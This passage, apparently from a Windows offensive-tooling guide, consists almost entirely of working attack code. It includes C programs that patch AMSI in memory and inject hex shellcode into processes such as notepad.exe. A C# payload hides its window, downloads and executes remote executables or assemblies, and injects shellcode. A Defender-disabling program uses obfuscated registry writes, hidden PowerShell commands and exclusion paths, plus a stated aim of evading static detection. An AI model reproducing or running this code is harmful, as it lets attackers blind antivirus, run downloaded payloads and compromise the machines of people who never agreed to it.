int main(int argc, char* argv[]) {
    printf("=== AMSI Bypass ===\n");
    printf("Multi-stage bypass with anti-analysis protection\n\n");

    // Parse command-line arguments
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--no-checks") == 0 || strcmp(argv[i], "-n") == 0) {
            g_skip_anti_analysis = TRUE;
            printf("[*] Anti-analysis checks disabled\n");
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            printf("Usage: %s [options]\n", argv[0]);
            printf("Options:\n");
            printf("  --no-checks, -n    Skip anti-analysis checks (for VMs/testing)\n");
            printf("  --help, -h         Show this help message\n");
            return 0;
        }
    }

    printf("\n");

    if (BypassAmsiAdvanced()) {
        TestAmsiBypass();

        // Only show success messages if bypass actually worked
        if (g_bypass_active) {
            printf("\n=== BYPASS SUCCESSFUL ===\n");
            printf("[*] Bypass techniques used:\n");
            printf("    - Anti-analysis (debugger/sandbox/VM detection)%s\n",
                   g_skip_anti_analysis ? " [SKIPPED]" : "");
            printf("    - Ntdll unhooking to remove EDR instrumentation\n");
            printf("    - Hardware breakpoint bypass (stealth)\n");
            printf("    - Fallback memory patch with E_INVALIDARG\n");
            printf("\n[+] Ready for malicious script execution\n");
        } else {
            printf("\n=== BYPASS FAILED ===\n");
            printf("[-] AMSI is still active and blocking malicious content\n");
            printf("[-] The bypass techniques did not successfully disable AMSI\n");
            printf("\n[*] Possible reasons:\n");
            printf("    - Windows Defender or EDR detected and blocked the bypass\n");
            printf("    - Memory protection prevented patching\n");
            printf("    - AMSI has additional protections in this environment\n");
            printf("    - Hardware breakpoint was cleared by security software\n");
        }

    } else {
        printf("[-] AMSI bypass initialization failed\n");
        return 1;
    }

    if (g_hwbp_ctx.thread_handle) {
        RemoveVectoredExceptionHandler(HardwareBypassHandler);
    }

    return 0;
}
```

### 2. Native Code with Indirect Syscalls

the c file gets flagged, but binary works(as a task try to evade detection from static code analysis)

```c
// amsi_native_bypass.c
// Compile: cl /O2 /GS- src\amsi_native_bypass.c /Fe:bin\amsi_bypass.exe ntdll.lib advapi32.lib

#include <windows.h>
#include <stdio.h>
#include <amsi.h>
#include <tlhelp32.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "amsi.lib")

// XOR key for obfuscation
#define XOR_KEY 0xAA

// NT API declarations
typedef NTSTATUS (NTAPI *NtProtectVirtualMemory_t)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
);

// Find syscall instruction in ntdll
PVOID FindSyscallInstruction() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return NULL;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)ntdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt);

    // Find .text section
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sections[i].Name, ".text", 5) == 0) {
            BYTE* start = (BYTE*)ntdll + sections[i].VirtualAddress;
            DWORD size = sections[i].Misc.VirtualSize;

            // Search for syscall instruction (0x0F 0x05)
            for (DWORD j = 0; j < size - 1; j++) {
                if (start[j] == 0x0F && start[j + 1] == 0x05) {
                    printf("[+] Found syscall instruction at: 0x%p\n", &start[j]);
                    return &start[j];
                }
            }
        }
    }

    return NULL;
}

// Extract syscall number from function
DWORD GetSyscallNumber(PVOID function_address) {
    BYTE* func = (BYTE*)function_address;

    // Pattern: mov r10, rcx; mov eax, <syscall_number>
    // Bytes: 4C 8B D1 B8 XX XX XX XX
    for (int i = 0; i < 32; i++) {
        if (func[i] == 0xB8) {  // mov eax, imm32
            return *(DWORD*)&func[i + 1];
        }
    }

    return 0;
}

// Patch AMSI using NT API (more evasive than VirtualProtect)
BOOL PatchAmsiWithNtAPI() {
    printf("[*] Patching AMSI using NtProtectVirtualMemory...\n");

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        printf("[-] Failed to get ntdll handle\n");
        return FALSE;
    }

    NtProtectVirtualMemory_t pNtProtectVirtualMemory =
        (NtProtectVirtualMemory_t)GetProcAddress(ntdll, "NtProtectVirtualMemory");

    if (!pNtProtectVirtualMemory) {
        printf("[-] Failed to get NtProtectVirtualMemory\n");
        return FALSE;
    }

    DWORD ssn = GetSyscallNumber(pNtProtectVirtualMemory);
    if (ssn) {
        printf("[+] NtProtectVirtualMemory SSN: 0x%X\n", ssn);
    }

    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) {
        printf("[-] Failed to load amsi.dll\n");
        return FALSE;
    }

    PVOID amsi_scan_buffer = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!amsi_scan_buffer) {
        printf("[-] Failed to get AmsiScanBuffer\n");
        return FALSE;
    }

    printf("[+] AmsiScanBuffer at: 0x%p\n", amsi_scan_buffer);

    // Patch bytes: mov eax, 0x80070057 (E_INVALIDARG); ret
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    SIZE_T region_size = sizeof(patch);
    PVOID base_address = amsi_scan_buffer;
    ULONG old_protect = 0;

    // Use NtProtectVirtualMemory instead of VirtualProtect
    HANDLE current_process = (HANDLE)-1;
    NTSTATUS status = pNtProtectVirtualMemory(
        current_process,
        &base_address,
        &region_size,
        PAGE_EXECUTE_READWRITE,
        &old_protect
    );

    if (status != 0) {
        printf("[-] NtProtectVirtualMemory failed: 0x%X\n", status);
        return FALSE;
    }

    printf("[+] Memory protection changed to RWX\n");

    // Write patch
    memcpy(amsi_scan_buffer, patch, sizeof(patch));
    printf("[+] Patch written\n");

    // Restore protection
    status = pNtProtectVirtualMemory(
        current_process,
        &base_address,
        &region_size,
        old_protect,
        &old_protect
    );

    if (status == 0) {
        printf("[+] Memory protection restored\n");
    }

    return TRUE;
}


// Alternative: Patch via direct memory write (simpler)
BOOL PatchAmsiDirect() {
    printf("[*] Attempting direct AMSI patch...\n");

    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return FALSE;

    PVOID amsi_scan_buffer = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!amsi_scan_buffer) return FALSE;

    printf("[+] AmsiScanBuffer at: 0x%p\n", amsi_scan_buffer);

    DWORD old_protect;
    if (!VirtualProtect(amsi_scan_buffer, 16, PAGE_EXECUTE_READWRITE, &old_protect)) {
        printf("[-] VirtualProtect failed: %d\n", GetLastError());
        return FALSE;
    }

    // Patch: mov eax, 0x80070057; ret
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    memcpy(amsi_scan_buffer, patch, sizeof(patch));

    VirtualProtect(amsi_scan_buffer, 16, old_protect, &old_protect);

    printf("[+] Direct patch applied\n");
    return TRUE;
}

// Test if AMSI is bypassed
BOOL TestAmsiBypass() {
    printf("\n[*] Testing AMSI bypass...\n");

    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) {
        printf("[-] Failed to load amsi.dll\n");
        return FALSE;
    }

    typedef HRESULT (WINAPI* AmsiInitialize_t)(LPCWSTR, HAMSICONTEXT*);
    typedef HRESULT (WINAPI* AmsiScanBuffer_t)(HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, AMSI_RESULT*);
    typedef void (WINAPI* AmsiUninitialize_t)(HAMSICONTEXT);

    AmsiInitialize_t pAmsiInitialize = (AmsiInitialize_t)GetProcAddress(amsi, "AmsiInitialize");
    AmsiScanBuffer_t pAmsiScanBuffer = (AmsiScanBuffer_t)GetProcAddress(amsi, "AmsiScanBuffer");
    AmsiUninitialize_t pAmsiUninitialize = (AmsiUninitialize_t)GetProcAddress(amsi, "AmsiUninitialize");

    if (!pAmsiInitialize || !pAmsiScanBuffer) {
        printf("[-] Failed to get AMSI functions\n");
        return FALSE;
    }

    HAMSICONTEXT ctx = NULL;
    HRESULT hr = pAmsiInitialize(L"TestApp", &ctx);
    if (FAILED(hr)) {
        printf("[-] AmsiInitialize failed: 0x%X\n", hr);
        return FALSE;
    }

    // Test with AMSI test sample
    const char* test_sample = "AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386";
    AMSI_RESULT result = AMSI_RESULT_CLEAN;

    hr = pAmsiScanBuffer(ctx, (PVOID)test_sample, (ULONG)strlen(test_sample),
                         L"TestSample", NULL, &result);

    printf("[*] AmsiScanBuffer returned: 0x%X\n", hr);
    printf("[*] Scan result: %d\n", result);

    if (hr == 0x80070057) {  // E_INVALIDARG
        printf("[+] BYPASS SUCCESSFUL - AMSI returned E_INVALIDARG\n");
        pAmsiUninitialize(ctx);
        return TRUE;
    } else if (result >= AMSI_RESULT_DETECTED) {
        printf("[-] BYPASS FAILED - AMSI detected malicious content\n");
        pAmsiUninitialize(ctx);
        return FALSE;
    } else {
        printf("[+] BYPASS SUCCESSFUL - Content not detected\n");
        pAmsiUninitialize(ctx);
        return TRUE;
    }
}

// Find process ID by name
DWORD FindProcessByName(const char* process_name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create process snapshot\n");
        return 0;
    }

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(snapshot, &pe32)) {
        CloseHandle(snapshot);
        return 0;
    }

    DWORD pid = 0;
    do {
        if (_stricmp(pe32.szExeFile, process_name) == 0) {
            pid = pe32.th32ProcessID;
            printf("[+] Found %s with PID: %d\n", process_name, pid);
            break;
        }
    } while (Process32Next(snapshot, &pe32));

    CloseHandle(snapshot);
    return pid;
}

// Convert hex string to bytes
unsigned char* HexToBytes(const char* hex_string, size_t* out_len) {
    size_t len = strlen(hex_string);
    if (len % 2 != 0) {
        printf("[-] Invalid hex string (odd length)\n");
        return NULL;
    }

    size_t byte_len = len / 2;
    unsigned char* bytes = (unsigned char*)malloc(byte_len);
    if (!bytes) {
        printf("[-] Memory allocation failed\n");
        return NULL;
    }

    for (size_t i = 0; i < byte_len; i++) {
        char byte_str[3] = { hex_string[i * 2], hex_string[i * 2 + 1], '\0' };
        bytes[i] = (unsigned char)strtol(byte_str, NULL, 16);
    }

    *out_len = byte_len;
    return bytes;
}

// Inject shellcode into target process
BOOL InjectPayload(DWORD pid, unsigned char* payload, size_t payload_size) {
    printf("\n[*] Injecting payload into PID %d...\n", pid);
    printf("[+] Payload size: %zu bytes\n", payload_size);

    // Open target process
    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) {
        printf("[-] Failed to open process: %d\n", GetLastError());
        return FALSE;
    }

    printf("[+] Process handle obtained\n");

    // Allocate memory in target
    PVOID remoteBuf = VirtualAllocEx(hProc, NULL, payload_size,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!remoteBuf) {
        printf("[-] VirtualAllocEx failed: %d\n", GetLastError());
        CloseHandle(hProc);
        return FALSE;
    }

    printf("[+] Allocated memory at: 0x%p\n", remoteBuf);

    // Write payload
    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, remoteBuf, payload, payload_size, &written)) {
        printf("[-] WriteProcessMemory failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return FALSE;
    }

    printf("[+] Wrote %zu bytes\n", written);

    // Execute via remote thread
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remoteBuf,
                                       NULL, 0, NULL);

    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return FALSE;
    }

    printf("[+] Remote thread created\n");
    printf("[+] Payload injected successfully!\n");

    WaitForSingleObject(hThread, 2000);

    CloseHandle(hThread);
    CloseHandle(hProc);

    return TRUE;
}

int main(int argc, char* argv[]) {
    // Check arguments
    if (argc < 3) {
        printf("Usage: %s <process_name> <shellcode_hex>\n", argv[0]);
        return 1;
    }

    const char* target_process = argv[1];
    const char* shellcode_hex = argv[2];

    // Convert hex shellcode to bytes
    size_t payload_size = 0;
    unsigned char* payload = HexToBytes(shellcode_hex, &payload_size);
    if (!payload) {
        printf("[-] Failed to parse shellcode\n");
        return 1;
    }

    printf("[+] Shellcode parsed: %zu bytes\n\n", payload_size);

    // Step 1: Bypass AMSI
    printf("[*] Step 1: Bypassing AMSI...\n");
    BOOL amsi_bypassed = PatchAmsiWithNtAPI();
    if (!amsi_bypassed) {
        printf("[*] Falling back to direct method...\n");
        amsi_bypassed = PatchAmsiDirect();
    }

    if (!amsi_bypassed) {
        printf("[-] AMSI bypass failed\n");
        free(payload);
        return 1;
    }

    // Verify AMSI bypass
    if (!TestAmsiBypass()) {
        printf("[-] AMSI bypass verification failed\n");
        free(payload);
        return 1;
    }

    printf("\n[+] AMSI successfully bypassed!\n");

    // Step 2: Find target process
    printf("\n[*] Step 2: Finding target process '%s'...\n", target_process);
    DWORD pid = FindProcessByName(target_process);

    if (pid == 0) {
        printf("[-] Process '%s' not found\n", target_process);
        printf("[*] Make sure the process is running\n");
        free(payload);
        return 1;
    }

    // Step 3: Inject payload
    printf("\n[*] Step 3: Injecting payload...\n");
    if (!InjectPayload(pid, payload, payload_size)) {
        printf("[-] Payload injection failed\n");
        free(payload);
        return 1;
    }

    printf("\n[+] All steps completed successfully!\n");
    free(payload);

    return 0;
}
```

**Compile and Run:**

```bash
# Compile
cl /O2 /GS- src\amsi_native_bypass.c /Fe:bin\amsi_bypass.exe ntdll.lib advapi32.lib

# Usage
.\bin\amsi_bypass.exe <process_name> <shellcode_hex>

.\bin\amsi_bypass.exe notepad.exe 505152535657556a605a6863616c6354594883ec2865488b32488b7618488b761048ad488b30488b7e3003573c8b5c17288b741f204801fe8b541f240fb72c178d5202ad813c0757696e4575ef8b741f1c4801fe8b34ae4801f799ffd74883c4305d5f5e5b5a5958c3
```

### 3. Compiled C# Assemblies (Execute-Assembly)

```csharp
// ExecuteAssemblyPayload.cs
// Compile: csc /target:exe /out:payload.exe ExecuteAssemblyPayload.cs

using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Runtime.InteropServices;
using System.Text;

namespace AmsiBypass
{
    class ExecuteAssemblyPayload
    {
        // P/Invoke declarations for advanced operations
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        const int SW_HIDE = 0;
        const int SW_SHOW = 5;

        static void Main(string[] args)
        {
            // Hide console window for stealth
            IntPtr handle = GetConsoleWindow();
            ShowWindow(handle, SW_HIDE);

            Console.WriteLine("[*] Execute-Assembly Payload - AMSI Bypass Demo");
            Console.WriteLine("[*] This code runs without AMSI scanning\n");

            if (args.Length > 0)
            {
                switch (args[0].ToLower())
                {
                    case "enum":
                        EnumerateSystem();
                        break;
                    case "download":
                        if (args.Length > 1)
                            DownloadAndExecute(args[1]);
                        else
                            Console.WriteLine("[-] Usage: payload.exe download <url>");
                        break;
                    case "exec":
                        if (args.Length > 1)
                            ExecuteCommand(string.Join(" ", args, 1, args.Length - 1));
                        else
                            Console.WriteLine("[-] Usage: payload.exe exec <command>");
                        break;
                    case "inject":
                        if (args.Length > 2)
                            InjectShellcode(args[1], args[2]);
                        else
                            Console.WriteLine("[-] Usage: payload.exe inject <pid> <shellcode_hex>");
                        break;
                    default:
                        ShowUsage();
                        break;
                }
            }
            else
            {
                ShowUsage();
            }

            // Show window again before exit
            ShowWindow(handle, SW_SHOW);
        }

        static void ShowUsage()
        {
            Console.WriteLine("Usage:");
            Console.WriteLine("  payload.exe enum              - Enumerate system information");
            Console.WriteLine("  payload.exe download <url>    - Download and execute payload");
            Console.WriteLine("  payload.exe exec <command>    - Execute command");
            Console.WriteLine("  payload.exe inject <pid> <sc> - Inject shellcode into process");
            Console.WriteLine("\nNote: This bypasses AMSI because it's compiled .NET code");
        }

        static void EnumerateSystem()
        {
            Console.WriteLine("[*] System Enumeration (AMSI-free)\n");

            // Computer info
            Console.WriteLine($"[+] Computer Name: {Environment.MachineName}");
            Console.WriteLine($"[+] User Name: {Environment.UserName}");
            Console.WriteLine($"[+] Domain: {Environment.UserDomainName}");
            Console.WriteLine($"[+] OS Version: {Environment.OSVersion}");
            Console.WriteLine($"[+] 64-bit OS: {Environment.Is64BitOperatingSystem}");
            Console.WriteLine($"[+] 64-bit Process: {Environment.Is64BitProcess}");
            Console.WriteLine($"[+] Processor Count: {Environment.ProcessorCount}");
            Console.WriteLine($"[+] CLR Version: {Environment.Version}");

            // Check privileges
            Console.WriteLine($"\n[*] Checking Privileges:");
            var identity = System.Security.Principal.WindowsIdentity.GetCurrent();
            var principal = new System.Security.Principal.WindowsPrincipal(identity);
            bool isAdmin = principal.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            Console.WriteLine($"[+] Running as Administrator: {isAdmin}");
            Console.WriteLine($"[+] User SID: {identity.User}");

            // Network info
            Console.WriteLine($"\n[*] Network Information:");
            try
            {
                string hostName = Dns.GetHostName();
                IPHostEntry hostEntry = Dns.GetHostEntry(hostName);
                foreach (IPAddress ip in hostEntry.AddressList)
                {
                    if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                    {
                        Console.WriteLine($"[+] IP Address: {ip}");
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Network enum error: {ex.Message}");
            }

            // Running processes (high-value targets)
            Console.WriteLine($"\n[*] High-Value Processes:");
            string[] targetProcesses = { "lsass", "explorer", "winlogon", "services", "svchost" };
            foreach (var proc in Process.GetProcesses())
            {
                foreach (var target in targetProcesses)
                {
                    if (proc.ProcessName.ToLower().Contains(target))
                    {
                        try
                        {
                            Console.WriteLine($"[+] {proc.ProcessName} (PID: {proc.Id})");
                        }
                        catch { }
                    }
                }
            }

            // AV/EDR detection
            Console.WriteLine($"\n[*] Security Product Detection:");
            string[] securityProcesses = { "MsMpEng", "MsSense", "SenseCncProxy", "SenseIR",
                                          "CrowdStrike", "CsFalcon", "CSAgent", "elastic-agent",
                                          "elastic-endpoint", "SentinelAgent", "SentinelOne" };
            bool foundSecurity = false;
            foreach (var proc in Process.GetProcesses())
            {
                foreach (var secProc in securityProcesses)
                {
                    if (proc.ProcessName.ToLower().Contains(secProc.ToLower()))
                    {
                        Console.WriteLine($"[!] Detected: {proc.ProcessName}");
                        foundSecurity = true;
                    }
                }
            }
            if (!foundSecurity)
            {
                Console.WriteLine("[+] No common security products detected");
            }
        }

        static void ExecuteCommand(string command)
        {
            Console.WriteLine($"[*] Executing: {command}\n");

            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c {command}",
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                using (Process process = Process.Start(psi))
                {
                    string output = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();
                    process.WaitForExit();

                    if (!string.IsNullOrEmpty(output))
                    {
                        Console.WriteLine("[+] Output:");
                        Console.WriteLine(output);
                    }

                    if (!string.IsNullOrEmpty(error))
                    {
                        Console.WriteLine("[-] Error:");
                        Console.WriteLine(error);
                    }

                    Console.WriteLine($"\n[*] Exit Code: {process.ExitCode}");
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Execution failed: {ex.Message}");
            }
        }

        static void DownloadAndExecute(string url)
        {
            Console.WriteLine($"[*] Downloading from: {url}");

            try
            {
                using (WebClient client = new WebClient())
                {
                    // Add user agent to avoid basic detection
                    client.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36");

                    byte[] data = client.DownloadData(url);
                    Console.WriteLine($"[+] Downloaded {data.Length} bytes");

                    // Determine file type and execute appropriately
                    if (url.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
                    {
                        string tempPath = Path.Combine(Path.GetTempPath(), Path.GetRandomFileName() + ".exe");
                        File.WriteAllBytes(tempPath, data);
                        Console.WriteLine($"[*] Saved to: {tempPath}");
                        Console.WriteLine("[*] Executing...");

                        Process.Start(tempPath);
                        Console.WriteLine("[+] Execution started");
                    }
                    else if (url.EndsWith(".dll", StringComparison.OrdinalIgnoreCase))
                    {
                        Console.WriteLine("[*] Loading .NET assembly from memory...");
                        System.Reflection.Assembly assembly = System.Reflection.Assembly.Load(data);

                        // Try to find and invoke entry point
                        var entryPoint = assembly.EntryPoint;
                        if (entryPoint != null)
                        {
                            Console.WriteLine($"[+] Found entry point: {entryPoint.Name}");
                            entryPoint.Invoke(null, new object[] { new string[] { } });
                        }
                        else
                        {
                            Console.WriteLine("[-] No entry point found in assembly");
                        }
                    }
                    else
                    {
                        // Assume it's a script or text payload
                        string content = Encoding.UTF8.GetString(data);
                        Console.WriteLine("[+] Downloaded content:");
                        Console.WriteLine(content);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Download/Execute failed: {ex.Message}");
            }
        }

        static void InjectShellcode(string pidStr, string shellcodeHex)
        {
            Console.WriteLine("[*] Shellcode Injection (AMSI-free)");

            try
            {
                int pid = int.Parse(pidStr);
                byte[] shellcode = HexStringToByteArray(shellcodeHex);

                Console.WriteLine($"[*] Target PID: {pid}");
                Console.WriteLine($"[*] Shellcode size: {shellcode.Length} bytes");

                // P/Invoke for injection
                IntPtr hProcess = OpenProcess(PROCESS_ALL_ACCESS, false, pid);
                if (hProcess == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to open process");
                    return;
                }

                IntPtr allocMem = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)shellcode.Length,
                                                 MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (allocMem == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to allocate memory");
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine($"[+] Allocated memory at: 0x{allocMem.ToInt64():X}");

                IntPtr bytesWritten;
                if (!WriteProcessMemory(hProcess, allocMem, shellcode, (uint)shellcode.Length, out bytesWritten))
                {
                    Console.WriteLine("[-] Failed to write shellcode");
                    VirtualFreeEx(hProcess, allocMem, 0, MEM_RELEASE);
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine($"[+] Wrote {bytesWritten} bytes");

                IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, allocMem, IntPtr.Zero, 0, IntPtr.Zero);
                if (hThread == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to create remote thread");
                    VirtualFreeEx(hProcess, allocMem, 0, MEM_RELEASE);
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine("[+] Remote thread created successfully");
                Console.WriteLine("[+] Shellcode injection complete");

                CloseHandle(hThread);
                CloseHandle(hProcess);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Injection failed: {ex.Message}");
            }
        }

        static byte[] HexStringToByteArray(string hex)
        {
            hex = hex.Replace(" ", "").Replace("0x", "").Replace(",", "");
            byte[] bytes = new byte[hex.Length / 2];
            for (int i = 0; i < bytes.Length; i++)
            {
                bytes[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
            }
            return bytes;
        }

        // P/Invoke declarations for injection
        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("kernel32.dll")]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [DllImport("kernel32.dll")]
        static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint dwFreeType);

        [DllImport("kernel32.dll")]
        static extern bool CloseHandle(IntPtr hObject);

        const int PROCESS_ALL_ACCESS = 0x1F0FFF;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint MEM_RELEASE = 0x8000;
        const uint PAGE_EXECUTE_READWRITE = 0x40;
    }
}
```

```c
// defender_stealth.c
// Compile: cl /O2 /GS- src\defender_stealth.c /Fe:bin\defender_stealth.exe advapi32.lib
// Requires Administrator privileges

#include <windows.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")

// XOR obfuscation for strings
void xor_decrypt(char* str, int len, char key) {
    for (int i = 0; i < len; i++) {
        str[i] ^= key;
    }
}

// Obfuscated strings (XOR with 0x42)
char reg_path1[] = {0x34, 0x2f, 0x24, 0x36, 0x30, 0x21, 0x34, 0x27, 0x5c, 0x30, 0x29, 0x21, 0x2d, 0x33, 0x2b, 0x37, 0x2e, 0x36, 0x5c, 0x30, 0x29, 0x21, 0x2d, 0x33, 0x2b, 0x37, 0x2e, 0x36, 0x5c, 0x30, 0x29, 0x2d, 0x2d, 0x2b, 0x31, 0x37, 0x5c, 0x30, 0x29, 0x2e, 0x2c, 0x2b, 0x31, 0x37, 0x5c, 0x24, 0x27, 0x28, 0x27, 0x2e, 0x26, 0x27, 0x32, 0x5c, 0x34, 0x27, 0x21, 0x2c, 0x6e, 0x36, 0x29, 0x2d, 0x27, 0x5c, 0x30, 0x32, 0x2b, 0x36, 0x27, 0x21, 0x36, 0x29, 0x2b, 0x2e, 0x00};

// Check if running as administrator
BOOL IsElevated() {
    BOOL elevated = FALSE;
    HANDLE token = NULL;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elevation;
        DWORD size = sizeof(TOKEN_ELEVATION);

        if (GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size)) {
            elevated = elevation.TokenIsElevated;
        }
        CloseHandle(token);
    }

    return elevated;
}

// Indirect PowerShell execution to avoid detection
BOOL ExecuteStealthCommand(const char* cmd) {
    // Create a batch file to execute the command
    char batch_path[MAX_PATH];
    GetTempPathA(MAX_PATH, batch_path);
    strcat_s(batch_path, MAX_PATH, "tmp.bat");

    FILE* f;
    if (fopen_s(&f, batch_path, "w") == 0) {
        fprintf(f, "@echo off\n");
        fprintf(f, "%s\n", cmd);
        fprintf(f, "del \"%%~f0\"\n");  // Self-delete
        fclose(f);

        // Execute batch file hidden
        STARTUPINFOA si = {sizeof(si)};
        PROCESS_INFORMATION pi;
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;

        if (CreateProcessA(NULL, batch_path, NULL, NULL, FALSE,
                          CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 5000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return TRUE;
        }
    }

    return FALSE;
}

// Disable via registry (obfuscated)
BOOL DisableViaRegistry() {
    printf("[*] Applying configuration changes...\n");

    HKEY hKey;
    DWORD value = 1;

    // Path 1: Real-Time Protection
    const char* paths[] = {
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
        "SOFTWARE\\Microsoft\\Windows Defender\\Features"
    };

    const char* values1[] = {
        "DisableRealtimeMonitoring",
        "DisableBehaviorMonitoring",
        "DisableOnAccessProtection",
        "DisableScanOnRealtimeEnable"
    };

    const char* values2[] = {
        "DisableAntiSpyware",
        "DisableAntiVirus"
    };

    // Set Real-Time Protection keys
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, paths[0], 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        for (int i = 0; i < 4; i++) {
            RegSetValueExA(hKey, values1[i], 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        }
        RegCloseKey(hKey);
    }

    // Set Defender keys
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, paths[1], 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        for (int i = 0; i < 2; i++) {
            RegSetValueExA(hKey, values2[i], 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        }
        RegCloseKey(hKey);
    }

    printf("[+] Configuration applied\n");
    return TRUE;
}

// Disable via PowerShell (indirect)
BOOL DisableViaPowerShell() {
    printf("[*] Executing configuration commands...\n");

    // Build commands that are less suspicious
    const char* commands[] = {
        "powershell -w hidden -c \"Set-MpPreference -DisableRealtimeMonitoring 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableBehaviorMonitoring 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableIOAVProtection 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableScriptScanning 1\"",
        "powershell -w hidden -c \"Set-MpPreference -MAPSReporting 0\"",
        "powershell -w hidden -c \"Set-MpPreference -SubmitSamplesConsent 2\"",
        "powershell -w hidden -c \"Add-MpPreference -ExclusionPath 'C:\\Windows_Mitigations_Lab'\"",
        "powershell -w hidden -c \"Add-MpPreference -ExclusionProcess 'payload.exe'\""
    };

    for (int i = 0; i < 8; i++) {
